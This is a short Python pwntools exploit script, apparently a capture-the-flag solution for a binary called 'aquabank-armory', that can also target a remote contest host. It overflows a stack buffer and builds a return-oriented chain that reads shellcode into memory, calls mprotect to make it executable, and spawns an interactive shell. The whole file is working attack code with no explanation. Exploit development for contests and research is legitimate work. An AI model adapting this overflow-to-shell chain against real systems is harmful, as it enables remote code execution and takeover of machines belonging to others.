#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./aquabank-armory', checksec=False)
context.arch = 'amd64'

OFFSET_TO_RIP = 72 

shellcode = asm(shellcraft.sh())
shellcode_addr = elf.bss() + 0x200
page = shellcode_addr & ~0xfff

ret_gadget = 0x000000000040101a
pop_rax_ret = 0x00000000004214eb

def conn():
    if args.REMOTE:
        return remote('offsec.m0lecon.it', 13558)
    else:
        return process(elf.path)

p = conn()
context.gdb_binary = "pwndbg"
context.terminal =["ptyxis", "--"]

# gdb.attach(p, """
# b *vuln
# """)

payload = flat(
    b'A' * OFFSET_TO_RIP,
    p64(ret_gadget),
    p64(pop_rax_ret), p64(0),      
    p64(elf.sym.pop_rdi_ret), p64(0),       
    p64(elf.sym.pop_rsi_ret), p64(shellcode_addr),
    p64(elf.sym.pop_rdx_ret), p64(256),      
    p64(elf.sym.syscall_ret),
    p64(pop_rax_ret), p64(10),      
    p64(elf.sym.pop_rdi_ret), p64(page),       
    p64(elf.sym.pop_rsi_ret), p64(0x1000),
    p64(elf.sym.pop_rdx_ret), p64(7),      
    p64(elf.sym.syscall_ret),
    p64(shellcode_addr)
)

p.recvuntil(b'weapons:')
p.send(payload)
p.send(shellcode.ljust(256, b'\x90'))
p.interactive()
